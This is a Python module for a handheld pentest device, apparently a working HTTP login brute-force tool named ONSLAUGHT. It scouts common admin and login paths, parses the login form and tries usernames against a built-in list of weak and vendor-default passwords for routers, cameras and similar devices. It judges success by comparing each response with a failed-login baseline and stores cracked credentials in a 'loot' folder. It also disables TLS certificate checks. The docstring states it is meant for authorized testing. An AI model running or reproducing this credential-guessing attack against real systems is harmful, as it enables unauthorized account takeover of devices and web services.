"""ONSLAUGHT: scoped HTTP form login storm for authorized testing.

The engine discovers a login form on a target page (or common login paths),
then tests a local username/password list at a polite, rate-limited pace.
It detects success by an optional response keyword or by comparing each
response with a baseline failed login.  No attempt leaves the device except
the HTTP request to the operator-confirmed target; successful credentials are
saved only in the local loot tree with mode 0600.

Every launch requires Cinder's normal scope check and explicit confirmation.
Built-in lists are small; larger local wordlists can be selected from the
Onslaught screen.
"""

from __future__ import annotations

import collections
import gzip
import html.parser
import http.client
import http.cookiejar
import json
import os
import re
import secrets
import ssl
import threading
import time
import urllib.error
import urllib.parse
import urllib.request
from dataclasses import dataclass
from pathlib import Path

USER_AGENT = "CinderOnslaught/1.0 (authorized testing)"
MAX_BODY = 256 * 1024
MAX_ATTEMPTS = 5000
MAX_PASSWORDS = 20000
DEFAULT_DELAY = 0.25
DISCOVERY_PATHS = ("", "/login", "/admin", "/admin/login", "/wp-login.php",
                   "/signin", "/user/login", "/accounts/login",
                   "/manager/html")
DEFAULT_USERNAMES = ("admin", "root", "user", "administrator", "support")
#: Small built-in list so ONSLAUGHT works without any external wordlist.
DEFAULT_PASSWORDS = (
    "admin", "password", "123456", "12345678", "123456789", "1234567890",
    "admin123", "admin1234", "password1", "password123", "Password1",
    "Password123", "P@ssw0rd", "P@ssword", "qwerty", "qwerty123",
    "letmein", "letmein123", "welcome", "welcome1", "changeme",
    "changeme123", "root", "toor", "guest", "guest123", "support",
    "default", "secret", "login", "pass", "test", "test123", "system",
    "master", "monkey", "dragon", "iloveyou", "abc123", "111111",
    "000000", "654321", "1q2w3e4r", "1qaz2wsx", "zaq12wsx", "qazwsx",
    "cinder", "cinder123", "kali", "raspberry", "cardputer",
    "cardputerzero", "camera", "hikvision", "dahua", "tp-link", "tplink",
    "netgear", "linksys", "asus", "router", "wireless", "ubnt", "cisco",
    "1234", "12345", "admin@123", "Admin@123", "admin888", "root123",
)


class OnslaughtError(RuntimeError):
    pass


@dataclass
class LoginForm:
    page_url: str
    action_url: str
    method: str
    username_field: str
    password_field: str
    hidden: dict[str, str]
    submit_name: str = ""
    submit_value: str = ""

    def as_dict(self) -> dict:
        return {
            "page_url": self.page_url,
            "action_url": self.action_url,
            "method": self.method,
            "username_field": self.username_field,
            "password_field": self.password_field,
            "hidden_fields": sorted(self.hidden),
            "submit_field": self.submit_name,
        }


@dataclass
class _Response:
    status: int
    final_url: str
    path: str
    body: str
    size: int
    words: set[str]


@dataclass
class _Baseline:
    status: int
    path: str
    size: int
    words: set[str]


def config_path(paths) -> Path:
    return Path(paths.cache) / "onslaught.json"


def default_config() -> dict:
    return {
        "target": "",
        "usernames": ["admin", "root", "user"],
        "password_list": "",
        "success_keyword": "",
    }


def load_config(paths) -> dict:
    data = default_config()
    try:
        raw = json.loads(config_path(paths).read_text(encoding="utf-8"))
    except (OSError, ValueError, AttributeError):
        return data
    if not isinstance(raw, dict):
        return data
    target = raw.get("target")
    if isinstance(target, str):
        data["target"] = target.strip()[:500]
    usernames = raw.get("usernames")
    if isinstance(usernames, list):
        parsed = normalize_usernames(usernames)
        if parsed:
            data["usernames"] = parsed
    elif isinstance(usernames, str):
        parsed = normalize_usernames(usernames)
        if parsed:
            data["usernames"] = parsed
    password_list = raw.get("password_list")
    if isinstance(password_list, str):
        data["password_list"] = password_list.strip()[:400]
    keyword = raw.get("success_keyword")
    if isinstance(keyword, str):
        data["success_keyword"] = keyword.strip()[:120]
    return data


def save_config(paths, config: dict) -> bool:
    target = config_path(paths)
    try:
        target.parent.mkdir(parents=True, exist_ok=True)
        tmp = target.with_suffix(".tmp")
        clean = {
            "target": str(config.get("target") or "").strip()[:500],
            "usernames": normalize_usernames(config.get("usernames")),
            "password_list": str(config.get("password_list") or "").strip()[:400],
            "success_keyword": str(config.get("success_keyword") or "").strip()[:120],
        }
        tmp.write_text(json.dumps(clean, indent=2) + "\n", encoding="utf-8")
        try:
            os.chmod(tmp, 0o600)
        except OSError:
            pass
        os.replace(tmp, target)
        return True
    except (OSError, ValueError):
        return False


def normalize_target(text: str) -> str:
    raw = str(text or "").strip()
    if not raw:
        raise OnslaughtError("target URL is empty")
    if "://" not in raw:
        raw = "http://" + raw
    try:
        parts = urllib.parse.urlsplit(raw)
    except ValueError as exc:
        raise OnslaughtError(f"invalid URL: {exc}") from exc
    if parts.scheme.lower() not in ("http", "https"):
        raise OnslaughtError("target must be http:// or https://")
    if not parts.hostname:
        raise OnslaughtError("target needs a hostname or IP address")
    if len(raw) > 500:
        raise OnslaughtError("target URL is too long")
    return raw


def target_host(url: str) -> str:
    try:
        return urllib.parse.urlsplit(normalize_target(url)).hostname or ""
    except OnslaughtError:
        return ""


def normalize_usernames(value) -> list[str]:
    if isinstance(value, str):
        items = re.split(r"[,\s]+", value)
    elif isinstance(value, (list, tuple)):
        items = [str(item) for item in value]
    else:
        return []
    out: list[str] = []
    for item in items:
        clean = item.strip()
        if clean and clean not in out and len(clean) <= 80:
            out.append(clean)
        if len(out) >= 20:
            break
    return out


def load_passwords(path_or_empty="", paths=None) -> list[str]:
    value = str(path_or_empty or "").strip()
    if not value:
        return list(DEFAULT_PASSWORDS)
    path = Path(value).expanduser()
    if not path.is_absolute():
        if paths is not None:
            candidate = Path(paths.data) / "wordlists" / path
            if candidate.is_file():
                path = candidate
        if not path.is_file():
            candidate = Path("/usr/share/wordlists") / path
            if candidate.is_file():
                path = candidate
    if not path.is_file():
        raise OnslaughtError(f"password list not found: {path}")

    def collect(fh) -> list[str]:
        found: list[str] = []
        seen: set[str] = set()
        # Stream instead of loading a multi-megabyte wordlist into RAM: the
        # CardputerZero has limited memory and we only ever keep MAX_PASSWORDS.
        for raw_index, line in enumerate(fh):
            if raw_index >= MAX_PASSWORDS * 10:
                break
            item = str(line).rstrip("\r\n")
            if not item or item in seen:
                continue
            seen.add(item)
            found.append(item)
            if len(found) >= MAX_PASSWORDS:
                break
        return found

    try:
        if path.suffix.lower() == ".gz":
            with gzip.open(path, "rt", encoding="utf-8", errors="replace") as fh:
                passwords = collect(fh)
        else:
            with path.open("r", encoding="utf-8", errors="replace") as fh:
                passwords = collect(fh)
    except (OSError, EOFError, ValueError) as exc:
        raise OnslaughtError(f"cannot read password list: {exc}") from exc
    if not passwords:
        raise OnslaughtError("password list is empty")
    return passwords


def password_source_label(path_or_empty="") -> str:
    value = str(path_or_empty or "").strip()
    if not value:
        return f"built-in ({len(DEFAULT_PASSWORDS)})"
    return Path(value).name or value


def plan_counts(paths, usernames, password_list="") -> tuple[int, int, int]:
    users = normalize_usernames(usernames) or list(DEFAULT_USERNAMES)
    try:
        passwords = load_passwords(password_list, paths)
        total = min(MAX_ATTEMPTS, len(users) * len(passwords))
        return len(users), len(passwords), total
    except OnslaughtError:
        return len(users), 0, 0


def result_dir(paths) -> Path:
    return Path(paths.data) / "loot" / "onslaught"


# ---------------------------------------------------------------------------
# HTML form discovery


class _FormParser(html.parser.HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.forms: list[dict] = []
        self._current: dict | None = None

    def handle_starttag(self, tag, attrs):
        attrs = {str(k).lower(): ("" if v is None else str(v))
                 for k, v in attrs}
        tag = str(tag).lower()
        if tag == "form":
            self._finish()
            self._current = {
                "action": attrs.get("action", ""),
                "method": (attrs.get("method") or "GET").upper(),
                "hidden": {},
                "username": "",
                "text_fields": [],
                "password": "",
                "submit_name": "",
                "submit_value": "",
            }
        elif tag == "input" and self._current is not None:
            typ = (attrs.get("type") or "text").lower()
            name = (attrs.get("name") or "").strip()
            value = attrs.get("value") or ""
            if typ == "password":
                if not self._current["password"]:
                    self._current["password"] = name or attrs.get("id") or "password"
            elif typ == "hidden":
                if name:
                    self._current["hidden"][name] = value
            elif typ in ("text", "email", "search", "tel", "username", "login", ""):
                if name:
                    self._current["text_fields"].append(
                        f"{name} {attrs.get('id', '')} "
                        f"{attrs.get('placeholder', '')}".lower())
            elif typ == "submit":
                if not self._current["submit_name"]:
                    self._current["submit_name"] = name
                    self._current["submit_value"] = value or "Login"
        elif tag == "button" and self._current is not None:
            typ = (attrs.get("type") or "submit").lower()
            if typ in ("submit", "") and not self._current["submit_name"]:
                self._current["submit_name"] = (attrs.get("name") or "").strip()
                self._current["submit_value"] = (attrs.get("value") or "").strip()

    def handle_endtag(self, tag):
        if str(tag).lower() == "form":
            self._finish()

    def close(self):
        self._finish()
        super().close()

    def _finish(self):
        current, self._current = self._current, None
        if not current or not current["password"]:
            return
        fields = current["text_fields"]
        username = ""
        for label in fields:
            if any(token in label for token in ("user", "login", "email",
                                                 "account", "name")):
                username = label.split(" ", 1)[0]
                break
        if not username and fields:
            username = fields[0].split(" ", 1)[0]
        current["username"] = username or "username"
        self.forms.append(current)


def parse_login_form(html_text: str, page_url: str = "") -> LoginForm | None:
    parser = _FormParser()
    try:
        parser.feed(str(html_text or ""))
        parser.close()
    except Exception:
        return None
    page_host = _host_of(page_url)
    for raw in parser.forms:
        action = urllib.parse.urljoin(page_url, raw["action"] or page_url)
        if page_host and _host_of(action) != page_host:
            # Never send credentials to a form action on another host.
            continue
        method = raw["method"] if raw["method"] in ("GET", "POST") else "POST"
        return LoginForm(
            page_url=page_url,
            action_url=action,
            method=method,
            username_field=raw["username"],
            password_field=raw["password"],
            hidden=dict(raw["hidden"]),
            submit_name=raw["submit_name"],
            submit_value=raw["submit_value"],
        )
    return None


# ---------------------------------------------------------------------------
# HTTP helpers


def _host_of(url: str) -> str:
    try:
        return (urllib.parse.urlsplit(str(url or "")).hostname or "").lower()
    except ValueError:
        return ""


class _SameHostRedirectHandler(urllib.request.HTTPRedirectHandler):
    """Refuse redirects that leave the host of the original request."""

    def redirect_request(self, req, fp, code, msg, headers, newurl):
        parsed = urllib.parse.urlsplit(str(newurl or ""))
        original = urllib.parse.urlsplit(req.full_url)
        if (parsed.scheme not in ("http", "https") or not parsed.hostname
                or (parsed.hostname or "").lower()
                != (original.hostname or "").lower()):
            raise urllib.error.URLError("redirect blocked: leaves target host")
        return super().redirect_request(req, fp, code, msg, headers, newurl)


def _build_opener():
    jar = urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar())
    context = ssl._create_unverified_context()
    return urllib.request.build_opener(
        jar, _SameHostRedirectHandler(),
        urllib.request.HTTPSHandler(context=context))


def _request(opener, url: str, data: bytes | None = None,
             timeout: float = 8.0) -> tuple[int, str, str]:
    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "text/html,application/xhtml+xml,*/*;q=0.8",
        "Cache-Control": "no-cache",
    }
    if data is not None:
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    parsed = urllib.parse.urlsplit(str(url or ""))
    if parsed.scheme not in ("http", "https") or not parsed.hostname:
        raise OnslaughtError("request URL must be http(s)")
    request = urllib.request.Request(url, data=data, headers=headers)
    status = 0
    final = url
    raw = b""
    try:
        with opener.open(request, timeout=timeout) as response:
            status = int(getattr(response, "status", 200) or 200)
            final = response.geturl() or url
            raw = response.read(MAX_BODY + 1)
    except urllib.error.HTTPError as exc:
        status = int(exc.code or 0)
        final = exc.geturl() or url
        try:
            raw = exc.read(MAX_BODY + 1)
        except OSError:
            raw = b""
        finally:
            try:
                exc.close()
            except Exception:
                pass
    except (urllib.error.URLError, http.client.HTTPException, OSError,
            ValueError) as exc:
        reason = getattr(exc, "reason", exc)
        raise OnslaughtError(f"request failed: {reason}") from exc
    text = raw[:MAX_BODY].decode("utf-8", "replace")
    return status, final, text


def _words(text: str) -> set[str]:
    return set(re.findall(r"[a-z0-9_@.-]{2,}", str(text or "").lower()))


def _url_path(url: str) -> str:
    try:
        path = urllib.parse.urlsplit(url).path or "/"
    except ValueError:
        path = "/"
    return path.rstrip("/") or "/"


def _jaccard(left: set[str], right: set[str]) -> float:
    if not left and not right:
        return 1.0
    union = left | right
    return len(left & right) / len(union) if union else 1.0


def discover_login_form(opener, target: str, timeout: float = 8.0
                        ) -> tuple[LoginForm, str, str]:
    parsed = urllib.parse.urlsplit(target)
    root = f"{parsed.scheme}://{parsed.netloc}/"
    candidates = [target]
    for path in DISCOVERY_PATHS:
        if not path:
            continue
        candidate = urllib.parse.urljoin(root, path.lstrip("/"))
        if candidate not in candidates:
            candidates.append(candidate)
    errors: list[str] = []
    for candidate in candidates:
        try:
            status, final, body = _request(opener, candidate, timeout=timeout)
        except OnslaughtError as exc:
            errors.append(str(exc))
            continue
        if status >= 500 or not body:
            continue
        form = parse_login_form(body, final)
        if form is not None:
            return form, candidate, body
    if errors and len(errors) == len(candidates):
        raise OnslaughtError(errors[-1])
    raise OnslaughtError("no HTML login form found on target")


def _response_from(status: int, final: str, body: str) -> _Response:
    text = str(body or "")
    return _Response(status=status, final_url=final, path=_url_path(final),
                     body=text, size=len(text.encode("utf-8", "replace")),
                     words=_words(text))


def _submit(opener, form: LoginForm, username: str, password: str,
            timeout: float = 8.0) -> _Response:
    fields = dict(form.hidden or {})
    fields[form.username_field] = username
    fields[form.password_field] = password
    if form.submit_name:
        fields[form.submit_name] = form.submit_value
    encoded = urllib.parse.urlencode(fields, doseq=True)
    action = form.action_url or form.page_url
    if form.page_url and _host_of(action) != _host_of(form.page_url):
        raise OnslaughtError("login form action leaves the target host")
    if form.method == "GET":
        sep = "&" if "?" in action else "?"
        status, final, body = _request(
            opener, action + sep + encoded, timeout=timeout)
    else:
        status, final, body = _request(
            opener, action, data=encoded.encode("utf-8"), timeout=timeout)
    return _response_from(status, final, body)


def _looks_like_success(keyword: str, baseline: _Baseline | None,
                        result: _Response) -> bool:
    if result.status >= 500:
        return False
    if result.status == 429:
        return False
    if keyword:
        return str(keyword).casefold() in result.body.casefold()
    if baseline is None:
        return False
    if result.path != baseline.path:
        return True
    similarity = _jaccard(result.words, baseline.words)
    if similarity < 0.35:
        return True
    if similarity < 0.55 and abs(result.size - baseline.size) > 30:
        return True
    return False


# ---------------------------------------------------------------------------
# Session


class OnslaughtSession:
    """One background login storm with live telemetry for the UI."""

    def __init__(self, paths, target: str = "", usernames=None,
                 password_list: str = "", success_keyword: str = "",
                 delay: float = DEFAULT_DELAY, timeout: float = 8.0,
                 max_attempts: int = MAX_ATTEMPTS, log=None,
                 opener_factory=None):
        self.paths = paths
        self.target = str(target or "").strip()
        self.usernames = normalize_usernames(
            usernames if usernames is not None else DEFAULT_USERNAMES)
        self.password_list = str(password_list or "").strip()
        self.success_keyword = str(success_keyword or "").strip()
        self.delay = max(0.0, min(5.0, float(delay)))
        self.timeout = max(1.5, min(30.0, float(timeout)))
        self.max_attempts = max(1, min(MAX_ATTEMPTS, int(max_attempts)))
        self.log = log
        self._opener_factory = opener_factory or _build_opener
        self._lock = threading.RLock()
        self._stop = threading.Event()
        self._thread: threading.Thread | None = None
        self._reset()

    def _reset(self) -> None:
        with getattr(self, "_lock", threading.RLock()):
            self.state = "idle"
            self.error = ""
            self.running = False
            self.stage = "ready"
            self.attempts = 0
            self.total = 0
            self.current_user = ""
            self.current_pass = ""
            self.last_user = ""
            self.last_pass = ""
            self.found = False
            self.found_user = ""
            self.found_pass = ""
            self.status_code = 0
            self.response_size = 0
            self.last_note = ""
            self.rate = 0.0
            self.started_at = 0.0
            self.finished_at = 0.0
            self.password_label = password_source_label(self.password_list)
            self.form = ""
            self.result_path = ""
            self.pages = 0
            self.recent_times: collections.deque[float] = collections.deque(maxlen=60)
            self.logs: collections.deque[str] = collections.deque(maxlen=80)

    def _event(self, message: str, **fields) -> None:
        if self.log is None:
            return
        try:
            self.log.event("onslaught", message, **fields)
        except Exception:
            pass

    def _log(self, line: str) -> None:
        with self._lock:
            self.logs.append(str(line))

    def start(self) -> tuple[bool, str]:
        with self._lock:
            if self.running:
                return False, "onslaught is already running"
        try:
            target = normalize_target(self.target)
        except OnslaughtError as exc:
            return False, str(exc)
        self.target = target
        self.usernames = normalize_usernames(self.usernames)
        if not self.usernames:
            return False, "enter at least one username"
        try:
            passwords = load_passwords(self.password_list, self.paths)
        except OnslaughtError as exc:
            return False, str(exc)
        total = min(self.max_attempts, len(self.usernames) * len(passwords))
        if total <= 0:
            return False, "no login attempts to run"
        self._reset()
        self._stop.clear()
        with self._lock:
            self.target = target
            self.total = total
            self.password_label = password_source_label(self.password_list)
            self.running = True
            self.state = "running"
            self.stage = "scouting"
            self.started_at = time.monotonic()
            self._log(f"$ onslaught {urllib.parse.urlsplit(target).netloc} "
                      f"{len(self.usernames)}u × {len(passwords)}p "
                      f"(cap {total})")
        self._event("start", target=target_host(target),
                    attempts=total, usernames=len(self.usernames),
                    passwords=len(passwords))
        self._thread = threading.Thread(
            target=self._run, args=(self.usernames, passwords, total),
            name="cinder-onslaught", daemon=True)
        self._thread.start()
        return True, f"storm started · {len(self.usernames)}u × {len(passwords)}p"

    def stop(self) -> None:
        self._stop.set()
        with self._lock:
            if self.running:
                self.stage = "aborting"

    def _run(self, usernames: list[str], passwords: list[str],
             total: int) -> None:
        state = "exhausted"
        error = ""
        result_path = ""
        try:
            opener = self._opener_factory()
            self._log("+ opening session and scouting login form")
            form, page, _body = discover_login_form(
                opener, self.target, timeout=self.timeout)
            with self._lock:
                self.form = form.action_url
                self.pages += 1
                self.stage = "probing"
                self._log(f"+ form {form.method} {form.action_url} "
                          f"fields={form.username_field}/{form.password_field}")
            if self._stop.is_set():
                state = "cancelled"
                with self._lock:
                    self.state = "cancelled"
                    self.stage = "aborted"
                    self._log("! storm aborted by operator")
                return
            baseline: _Baseline | None = None
            if not self.success_keyword:
                probe_user = "cinder_probe_" + secrets.token_hex(3)
                probe_pass = secrets.token_hex(8)
                probe = _submit(opener, form, probe_user, probe_pass,
                                timeout=self.timeout)
                baseline = _Baseline(probe.status, probe.path, probe.size,
                                     probe.words)
                with self._lock:
                    self.pages += 1
                    self.status_code = probe.status
                    self.response_size = probe.size
                    self._log(f"+ baseline HTTP {probe.status} · {probe.size}B")
                refreshed = parse_login_form(probe.body, probe.final_url)
                if refreshed is not None:
                    form = refreshed

            combos = []
            for password in passwords:
                for username in usernames:
                    combos.append((username, password))
                    if len(combos) >= total:
                        break
                if len(combos) >= total:
                    break

            with self._lock:
                self.stage = "storming"
            consecutive_errors = 0
            cancelled = False
            for index, (username, password) in enumerate(combos):
                if self._stop.is_set():
                    cancelled = True
                    break
                if index > 0 and self.delay > 0:
                    if self._stop.wait(self.delay):
                        cancelled = True
                        break
                with self._lock:
                    self.current_user = username
                    self.current_pass = password
                try:
                    result = _submit(opener, form, username, password,
                                     timeout=self.timeout)
                except OnslaughtError as exc:
                    consecutive_errors += 1
                    with self._lock:
                        self.attempts = index + 1
                        self.rate = self.attempts / max(
                            0.001, time.monotonic() - self.started_at)
                        self.pages += 1
                        self.last_note = str(exc)
                        self._log("!" + str(exc))
                    if consecutive_errors >= 3:
                        raise OnslaughtError(
                            f"target unreachable after 3 attempts: {exc}") from exc
                    continue
                consecutive_errors = 0
                success = _looks_like_success(self.success_keyword, baseline,
                                              result)
                if result.status == 429:
                    with self._lock:
                        self.attempts = index + 1
                        self.status_code = result.status
                        self.response_size = result.size
                        self.pages += 1
                        self.last_note = "HTTP 429 rate limited"
                    raise OnslaughtError(
                        "target rate-limited the storm (HTTP 429); aborted")
                now = time.monotonic()
                with self._lock:
                    self.attempts = index + 1
                    self.last_user = username
                    self.last_pass = password
                    self.status_code = result.status
                    self.response_size = result.size
                    self.recent_times.append(now)
                    elapsed = max(0.001, now - self.started_at)
                    self.rate = self.attempts / elapsed
                    self.pages += 1
                    if success:
                        self.found = True
                        self.found_user = username
                        self.found_pass = password
                        self.state = "breached"
                        self.stage = "breached"
                        state = "breached"
                        self._log(f"! ACCESS GRANTED {username}")
                    else:
                        self.last_note = (f"HTTP {result.status} · "
                                          f"{result.size}B")
                if success:
                    result_path = self._save_result(
                        username, password, self.attempts,
                        time.monotonic() - self.started_at)
                    with self._lock:
                        self.result_path = result_path
                    self._event("breach", target=target_host(self.target),
                                username=username,
                                attempts=self.attempts,
                                saved=result_path, ok=True)
                    break
                if result.status >= 500:
                    with self._lock:
                        self._log(f"! target HTTP {result.status}")
                refreshed = parse_login_form(result.body, result.final_url)
                if refreshed is not None:
                    form = refreshed
            if cancelled:
                state = "cancelled"
                with self._lock:
                    self.state = "cancelled"
                    self.stage = "aborted"
                    self._log("! storm aborted by operator")
            elif state != "breached":
                state = "exhausted"
                with self._lock:
                    self.state = "exhausted"
                    self.stage = "exhausted"
                    self._log("! wordlist exhausted · target still locked")
        except OnslaughtError as exc:
            state = "failed"
            error = str(exc)
            with self._lock:
                self.state = "failed"
                self.stage = "fault"
                self.error = error
                self._log("!" + error)
        except Exception as exc:
            state = "failed"
            error = f"{type(exc).__name__}: {exc}"
            with self._lock:
                self.state = "failed"
                self.stage = "fault"
                self.error = error
                self._log("!" + error)
        finally:
            with self._lock:
                self.running = False
                self.finished_at = time.monotonic()
                if state != "breached" and not self.state:
                    self.state = state
                if self.state == "running":
                    self.state = state
            self._event("finish", target=target_host(self.target),
                        state=state, ok=state == "breached",
                        attempts=self.attempts, error=error[:120])

    def _save_result(self, username: str, password: str, attempts: int,
                     elapsed: float) -> str:
        root = result_dir(self.paths)
        try:
            root.mkdir(parents=True, exist_ok=True, mode=0o700)
            try:
                os.chmod(root, 0o700)
            except OSError:
                pass
            stamp = time.strftime("%Y%m%d-%H%M%S")
            target_path = root / f"breach-{stamp}.json"
            suffix = 1
            while target_path.exists():
                suffix += 1
                target_path = root / f"breach-{stamp}-{suffix}.json"
            payload = {
                "target": self.target,
                "form": self.form,
                "username": username,
                "password": password,
                "attempts": attempts,
                "elapsed": round(elapsed, 2),
                "success_keyword": self.success_keyword,
                "time": time.strftime("%Y-%m-%dT%H:%M:%S%z"),
            }
            target_path.write_text(json.dumps(payload, indent=2) + "\n",
                                   encoding="utf-8")
            try:
                os.chmod(target_path, 0o600)
            except OSError:
                pass
            return str(target_path)
        except OSError:
            return ""

    def snapshot(self) -> dict:
        now = time.monotonic()
        with self._lock:
            started = self.started_at or now
            elapsed = ((self.finished_at or now) - started) if started else 0.0
            if not self.running and not self.finished_at and not self.started_at:
                elapsed = 0.0
            progress = ((self.attempts / self.total) if self.total
                        else (1.0 if self.state == "breached" else 0.0))
            if self.state in ("breached",):
                progress = 1.0
            return {
                "state": self.state,
                "running": self.running,
                "stage": self.stage,
                "error": self.error,
                "target": self.target,
                "target_host": target_host(self.target),
                "username_field": self.usernames[:6],
                "password_label": self.password_label,
                "success_keyword": self.success_keyword,
                "form": self.form,
                "attempts": self.attempts,
                "total": self.total,
                "progress": max(0.0, min(1.0, progress)),
                "rate": self.rate,
                "elapsed": max(0.0, elapsed),
                "pages": self.pages,
                "current_user": self.current_user,
                "current_pass": self.current_pass,
                "last_user": self.last_user,
                "last_pass": self.last_pass,
                "found": self.found,
                "found_user": self.found_user,
                "found_pass": self.found_pass,
                "status_code": self.status_code,
                "response_size": self.response_size,
                "last_note": self.last_note,
                "result_path": self.result_path,
                "recent_times": list(self.recent_times),
                "logs": list(self.logs)[-8:],
            }


def idle_status() -> dict:
    return {
        "state": "idle", "running": False, "stage": "ready", "error": "",
        "target": "", "target_host": "", "username_field": [],
        "password_label": password_source_label(""), "success_keyword": "",
        "form": "", "attempts": 0, "total": 0, "progress": 0.0, "rate": 0.0,
        "elapsed": 0.0, "pages": 0, "current_user": "", "current_pass": "",
        "last_user": "", "last_pass": "", "found": False,
        "found_user": "", "found_pass": "", "status_code": 0,
        "response_size": 0, "last_note": "", "result_path": "",
        "recent_times": [], "logs": [],
    }
